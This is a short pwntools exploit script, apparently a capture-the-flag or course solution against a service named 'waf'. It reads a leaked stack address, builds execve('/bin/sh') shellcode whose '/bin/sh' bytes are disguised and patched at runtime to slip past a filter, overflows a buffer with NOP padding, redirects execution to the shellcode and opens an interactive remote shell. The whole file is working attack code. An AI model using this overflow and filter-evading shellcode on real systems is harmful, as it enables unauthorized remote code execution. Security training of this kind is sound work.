from pwn import *

host = "6447.lol"
port = "3004"
local = "./waf"

# p = process(local)
p = remote(host, port)
context.arch = "amd64"

p.recvuntil(b'is: ')
ext = p.recvline().strip()
leak = int(ext, 16)
log.info(f"{hex(leak)}")

binsh = u64(b'/\x31in/s\x34\x00')

shellcode = asm(f"""
							mov rax, {binsh}
							push rax

							add byte ptr [rsp + 1], 0x31
							add byte ptr [rsp + 6], 0x34
							
							mov rax, 0x3b
							mov rdi, rsp
							mov rsi, 0
							mov rdx, 0
							syscall
""")
buffer_size = 0x110 + 8
payload = shellcode.ljust(buffer_size, b'\x90') + p64(leak)

p.sendline(payload)
p.interactive()
